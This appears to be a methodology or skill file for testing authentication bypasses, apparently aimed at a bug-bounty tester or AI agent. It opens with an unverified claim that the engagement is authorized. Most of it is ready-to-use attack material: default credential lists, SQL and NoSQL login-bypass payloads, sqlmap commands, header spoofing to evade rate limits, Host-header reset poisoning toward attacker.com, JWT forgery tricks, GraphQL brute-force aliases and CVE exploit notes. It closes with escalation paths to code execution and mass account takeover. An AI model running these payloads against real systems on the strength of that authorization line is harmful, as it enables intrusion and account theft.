# Authentication Bypass — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Default/Weak Credentials** — admin:admin, test:test, common password lists on login forms, admin panels, API dashboards
2. **Authentication Logic Flaws** — Response manipulation, status code bypass, auth type switching, fail-open conditions
3. **Password Reset Flaws** — Token predictability, host header injection, race conditions, token leakage in Referer, cross-use tokens
4. **MFA/2FA Bypass** — Code reuse, brute force, response manipulation, backup codes, direct navigation past MFA step
5. **Session Management** — Weak session tokens, session fixation, missing invalidation on password change/logout
6. **SQL Injection on Login** — SQLi in username/password fields bypassing credential validation
7. **Unauthenticated Endpoints** — Hidden APIs in JS files, session cookies issued without login, unprotected GraphQL mutations
8. **SSO/SAML/JWT Misconfiguration** — Example JWT accepted, SAML signature bypass, 302→200 redirect bypass, assertion replay
9. **CMS Portlet/Path Abuse** — Direct portlet access (Liferay p_p_id), self-registration on gated apps, xmlrpc.php
10. **Breached/Default Credentials** — Credential stuffing from public breach databases, default admin passwords
11. **Refresh Token Abuse** — Misconfigured token refresh granting auth for any user, expired token acceptance
12. **IP/Header-Based Auth Bypass** — Trusting X-Forwarded-For, X-Real-IP, X-Original-URL for access decisions
13. **Registration Flow Bypass** — Invite-only bypass, email verification skip, role assignment during signup
14. **Path Normalization Auth Bypass** — URL encoding, double encoding, path traversal, case variation, trailing dots/slashes
15. **Race Condition in Auth** — Parallel password reset, simultaneous MFA enrollment, concurrent session creation
16. **GraphQL Auth Bypass** — Mutations without auth checks, introspection leaking auth-gated fields, alias-based enumeration
17. **API Key/Token Leakage** — API keys in JS bundles, mobile app binaries, error messages, response headers, .env files
18. **Magic Link/Passwordless Auth Flaws** — Link prediction, link reuse, link theft via Referer/open redirect

## Testing Methodology

### Step 1: Map All Authentication Surfaces
```
# Identify every auth entry point
- Login page (web, mobile API, admin panel)
- Registration / signup
- Password reset / forgot password
- MFA / 2FA enrollment and verification
- OAuth / SSO / SAML endpoints
- API authentication (Bearer, API key, Basic, Digest)
- WebSocket authentication handshake
- GraphQL authentication mutations
- Magic link / passwordless login
- Remember-me / persistent login
- Account recovery / security questions
- Admin panels (separate from main app)
- Internal tools exposed externally
```

Document auth tokens in use:
- Session cookies (names, flags, domains)
- JWT (header.payload.signature — note algorithm)
- API keys (location: header, query param, body)
- Refresh tokens (storage, rotation policy)
- CSRF tokens (tied to session or not)

### Step 2: Default & Weak Credentials

**Common credential pairs:**
```
admin:admin          admin:password       admin:123456
admin:admin123       admin:12345678       admin:1234
root:root            root:toor            root:password
test:test            user:user            guest:guest
demo:demo            operator:operator    support:support
administrator:admin  sysadmin:sysadmin    webmaster:webmaster
```

**Technology-specific defaults:**
```
# Tomcat Manager
tomcat:tomcat, tomcat:s3cret, admin:tomcat, manager:manager

# Jenkins
admin:admin (no default password since 2.x — check /script console)

# Grafana
admin:admin (forced change on first login — check if enforced)

# phpMyAdmin
root:<empty>, root:root, root:mysql

# MongoDB
(no auth by default on old versions)

# Elasticsearch
elastic:changeme (X-Pack default)

# Redis
(no auth by default — test AUTH command)

# RabbitMQ
guest:guest (localhost only by default)

# Spring Boot Actuator
(no auth on /actuator endpoints by default)

# WordPress
admin:admin, admin:wordpress, check /wp-json/wp/v2/users for username enum
```

**Rate limiting bypass for brute force:**
```
# IP rotation headers
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
True-Client-IP: 127.0.0.1

# Increment IP per request
X-Forwarded-For: 1.2.3.{1-255}

# Null byte / Unicode in username to bypass account lockout
admin%00 → treated as "admin" by backend but different key for lockout
admin\u0000
ADMIN vs admin vs Admin (case variation)

# Parameter pollution
username=admin&username=victim (array handling may confuse lockout)

# Change request format
POST → PUT (may bypass rate limit middleware)
JSON body → form-urlencoded → multipart
```

### Step 3: SQL Injection on Login

**Classic auth bypass payloads:**
```
# Username field
' OR 1=1--
' OR 1=1#
' OR '1'='1
admin'--
admin' #
admin'/*
' OR 1=1 LIMIT 1--
' OR 1=1 LIMIT 1#
") OR ("1"="1
') OR ('1'='1'--

# Password field (when query is: WHERE user='X' AND pass='Y')
' OR '1'='1
' OR 1=1--
anything' OR 'x'='x

# MySQL specific
admin' OR 1=1-- -
admin'/*!50000 OR*/ 1=1-- -

# MongoDB (via JSON injection on login)
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": "admin", "password": {"$ne": "wrong"}}
{"username": {"$regex": "^admin"}, "password": {"$gt": ""}}
```

**Automated testing:**
```
sqlmap -u "https://target.tld/login" --data="username=admin&password=test" --level=3 --risk=3 --technique=BEUS
ghauri -u "https://target.tld/login" --data="username=admin&password=test" --level=3
```

### Step 4: Response Manipulation

**302 → 200 Bypass:**
1. Intercept the server response to a protected page request
2. Change `302 Found` → `200 OK`
3. Remove/modify `Location` header
4. Check if response body contains the authenticated page content
5. Automate with Burp Match & Replace across the app

**Status code / JSON manipulation:**
```
# Change failure responses
403 Forbidden → 200 OK
401 Unauthorized → 200 OK
302 Found → 200 OK

# Manipulate JSON response body
{"success": false} → {"success": true}
{"authenticated": false} → {"authenticated": true}
{"role": "user"} → {"role": "admin"}
{"error": "invalid"} → remove the error field entirely
```

**SSO redirect fail-open:**
1. Intercept SSO redirect response
2. Change `302` → `200`, delete `Location` header
3. If the app renders the protected page, SSO enforcement is client-side only

### Step 5: Path-Based Auth Bypass

**URL normalization differences between proxy and backend:**
```
# Trailing slash
/admin → 403    /admin/ → 200

# Case variation
/Admin   /ADMIN   /aDmIn

# Path traversal
/public/../admin
/./admin
/admin/./
//admin

# URL encoding
/%61dmin (a=0x61)
/admin%20
/admin%09
/admin%00

# Double encoding
/%2561dmin (double-encode 'a')
/admin%252f

# Unicode normalization
/adm%c0%afin
/a%e2%80%8bdmin (zero-width space)

# Semicolon (Tomcat, some Java servers)
/admin;anything
/admin;.js
/admin;.css
/admin..;/

# Spring Framework specific
/admin.json
/admin.html

# Adding path parameters
/admin;param=value
/admin%23fragment
```

**Verb/method tampering:**
```
# If POST /admin returns 403, try:
GET /admin
HEAD /admin
OPTIONS /admin
PUT /admin
PATCH /admin
DELETE /admin
TRACE /admin

# Method override headers
X-HTTP-Method: PUT
X-HTTP-Method-Override: PUT
X-Method-Override: PUT
_method=PATCH (in form body)
```

### Step 6: Header-Based Auth Bypass

**IP trust bypass:**
```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-Custom-IP-Authorization: 127.0.0.1
True-Client-IP: 127.0.0.1
Cluster-Client-IP: 127.0.0.1
X-ProxyUser-Ip: 127.0.0.1
Via: 1.0 127.0.0.1
Forwarded: for=127.0.0.1

# Internal network ranges
X-Forwarded-For: 10.0.0.1
X-Forwarded-For: 192.168.1.1
X-Forwarded-For: 172.16.0.1
```

**URL rewrite headers:**
```
# Backend processes different URL than auth proxy checked
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Custom-URL: /admin
```

### Step 7: JS Endpoint & API Key Discovery

```
# Download all JS files
katana -u https://target.tld -jc -d 3 -o js_urls.txt

# Extract endpoints from JS
linkfinder -i https://target.tld/main.js -o cli

# Manual regex for endpoints
grep -oP '["'"'"'](/[a-zA-Z0-9_/\-\.]+)["'"'"']' *.js | sort -u

# Look for API keys and secrets
grep -iE '(api[_-]?key|secret|token|password|credential|auth)' *.js
grep -oP '[a-zA-Z0-9]{32,}' *.js
```

Test discovered endpoints WITHOUT authentication — many internal APIs lack auth middleware.

### Step 8: Registration Flow Bypass

**Invite-only bypass:**
```
# Self-registration when registration is "disabled"
POST /api/register
POST /api/users
POST /api/signup
POST /graphql → mutation { createUser(...) }

# Invite token manipulation
POST /register?invite=AAAA → try invite=0, invite=null, invite=
# Brute force short invite tokens
# Check if invite validation is client-side only
```

**Email verification bypass:**
```
1. Register account without verifying email
2. Try accessing protected resources anyway
3. Check if verification is enforced per-request or just at registration
4. Use email+tag@domain.com (some systems treat as same account)
5. Race condition: verify while changing email simultaneously
```

**Role assignment during signup (mass assignment):**
```json
{"email": "test@test.com", "password": "test123", "role": "admin"}
{"email": "test@test.com", "password": "test123", "is_admin": true}
{"email": "test@test.com", "password": "test123", "group_id": 1}
{"email": "test@test.com", "password": "test123", "permissions": ["admin"]}
```

### Step 9: Password Reset Chain Attacks

**Host header poisoning:**
```
POST /reset-password HTTP/1.1
Host: attacker.com
...
email=victim@target.com

# Double Host header
Host: target.com
Host: attacker.com

# X-Forwarded-Host
Host: target.com
X-Forwarded-Host: attacker.com
```
If the app uses the Host header to build the reset link, the victim receives a link pointing to attacker.com with a valid reset token.

**Token predictability:**
```
# Request multiple reset tokens and analyze:
- Sequential? (token_123, token_124)
- Timestamp-based? (base64 decode → epoch time)
- Weak random? (short token, low entropy)
- UUID v1? (time-based, partially predictable)
- MD5(email)? MD5(email+timestamp)?
```

**Token cross-use:**
```
1. Request reset for attacker@target.com
2. Receive token T1
3. Use T1 but change email parameter to victim@target.com
4. If backend trusts the email param instead of the token binding → ATO
```

**Token leakage via Referer:**
```
1. Click reset link (token in URL)
2. Page loads external resources (images, scripts, analytics)
3. Token leaked in Referer header to external domains
```

### Step 10: CMS & Framework Specific

**Liferay:**
```
# Change p_p_id parameter to access different portlets
p_p_id=58 → Login portlet with Create Account functionality
p_p_id=20 → User admin portlet
```

**WordPress:**
```
/?author=1 (redirects to /author/admin/ — username enum)
/wp-json/wp/v2/users (JSON response with usernames)
/xmlrpc.php → wp.getUsersBlogs (brute force bypasses wp-login rate limiting)
/wp-admin/ /wp-login.php?action=register /wp-json/
```

**Drupal:**
```
/user/register  /admin/  /node/add  /?q=user/password
/CHANGELOG.txt (version disclosure → known auth bypasses)
```

**Spring Boot:**
```
/actuator (health, env, beans, heapdump — often unprotected)
/actuator/env → environment variables including secrets
/actuator/heapdump → memory dump containing tokens, passwords
/trace or /actuator/httptrace → recent HTTP requests with auth headers
```

### Step 11: JWT Authentication Bypass

**Quick checks (see jwt.md for full coverage):**
```
# Algorithm none
{"alg": "none"} → remove signature (empty string after second dot)

# Algorithm confusion RS256 → HS256
1. Get server's public key
2. Sign token with HS256 using the public key as the secret

# Example token abuse
1. Find sample/test JWTs in identity provider documentation
2. If backend only checks signature but not audience/issuer → access granted

# Kid (Key ID) injection
{"kid": "../../dev/null"} → empty key → HS256 with empty secret
{"kid": "' UNION SELECT 'secret' -- "} → SQLi to control signing key
```

### Step 12: Authentication Type Switching

```
# If the app uses typed authentication (e.g., type=2 for password)
1. Intercept login request
2. Find auth type indicators: type=2, auth_method=password, login_type=credentials
3. Change to: type=0, type=null, type="", remove parameter entirely
4. Backend may fall through to a code path accepting any credential

# Multi-factor downgrade
1. Intercept the MFA challenge response
2. Remove or change: mfa_required=false, step=1 (skip to final step)
3. Submit directly to the post-MFA endpoint
```

### Step 13: Refresh Token & Session Abuse

**Refresh token misconfiguration:**
```
POST /refresh/tokenlogin HTTP/1.1
Authorization: Bearer <valid_or_expired_token>

username=victim@target.tld
```
If the endpoint trusts the username parameter without validating the token binding → any user's session.

**Session cookie without authentication:**
```
1. Visit the app without logging in
2. Check if session cookies are set (Set-Cookie headers)
3. If a valid session cookie is returned pre-auth, test if it grants access
```

### Step 14: GraphQL Auth Bypass

```graphql
# Introspection to find auth-gated operations
{ __schema { types { name fields { name } } } }

# Test mutations without auth
mutation { createUser(email: "t@t.com", password: "t", role: "admin") { id } }
mutation { resetPassword(email: "victim@target.com") { token } }

# Alias-based brute force (bypass rate limiting)
{
  a: login(email: "admin@t.com", password: "pass1") { token }
  b: login(email: "admin@t.com", password: "pass2") { token }
  c: login(email: "admin@t.com", password: "pass3") { token }
}
```

---

## Writeup-Sourced Techniques

### JetBrains TeamCity Auth Bypass (CVE-2023-42793)
```
# /app/rest/users/id:1/tokens/new → creates admin auth token
# No authentication required on this endpoint
# Chain: auth bypass → token creation → admin access → RCE
```

### Adobe ColdFusion Auth Bypass (CVE-2023-29298)
```
# Path normalization bypass
# /CFIDE/adminapi/accessmanager.cfc → blocked
# //CFIDE/adminapi/accessmanager.cfc → bypasses path check
# Double-slash, path parameters, URL encoding variations
```

### Ingress-Nginx External Auth Bypass
```
# X-Original-URL or X-Rewrite-URL headers
# Backend processes different URL than auth proxy checked
```

### Admin Panel Self-Registration
```
# Admin panel separate from user panel — try registering on admin API:
POST /admin/api/register
{"username":"attacker","password":"pass","email":"a@b.com"}
# If registration endpoint exists on admin API → instant admin access
```

### Email Parser Exploitation (PortSwigger "Splitting the email atom")
```
# Different email parsing between auth system and application
# atom@domain.com vs "atom"@domain.com vs atom+tag@domain.com
# Parser A sees different emails, Parser B sees same email
# Chain: register with parsed-different email → access another account
```

### Step 15: Confirm and Escalate

**Verification checklist:**
- [ ] Bypass works consistently (not a fluke/cached response)
- [ ] Document exact steps from unauthenticated to authenticated
- [ ] Show what authenticated resources are accessible
- [ ] Demonstrate impact (data access, admin functions, other users' data)
- [ ] Check if bypass affects all users or specific roles

**Escalation paths:**
- Auth bypass → access admin panel → RCE (file upload, code execution)
- Auth bypass → access any user account → mass data exposure
- Auth bypass → modify other users → account takeover
- Auth bypass → access internal APIs → SSRF, data exfiltration
- Auth bypass + IDOR + no rate limit → mass ATO

## Sub-Skills
- Password reset poisoning via Host header → see [account-takeovers.md](account-takeovers.md)
- MFA/2FA bypass comprehensive techniques → see [2fa-bypass.md](2fa-bypass.md)
- OAuth/OpenID Connect flaws → see [oauth-authentication.md](oauth-authentication.md)
- JWT manipulation and exploitation → see [jwt.md](jwt.md)
- Session management attacks → see [session-attacks.md](session-attacks.md)
- SQL injection on login deep dive → see [sql-injection.md](sql-injection.md)
- GraphQL auth issues → see [graphql-api.md](graphql-api.md)

## References
- password reset token leaking allowed for ATO of an Uber account ($10,000, 100 upvotes)
- OneLogin authentication bypass on WordPress sites ($10,000 Uber, 58 upvotes)
- SAML Authentication Bypass on uchat.uberinternal.com ($8,500 Uber, 88 upvotes)
- [CRITICAL] Complete Account Takeover ($8,000 Uber, 89 upvotes)
- H1514 Viewing Password Protected Content ($3,000 Shopify, 192 upvotes)
- Authentication bypass leads to sensitive data exposure ($2,000 Slack, 10 upvotes)
- JetBrains TeamCity auth bypass CVE-2023-42793 (Rapid7)
- Adobe ColdFusion auth bypass CVE-2023-29298 (Rapid7)
- Ingress-nginx external auth bypass (xvnpw)
- Email parser differential for access control bypass (PortSwigger)
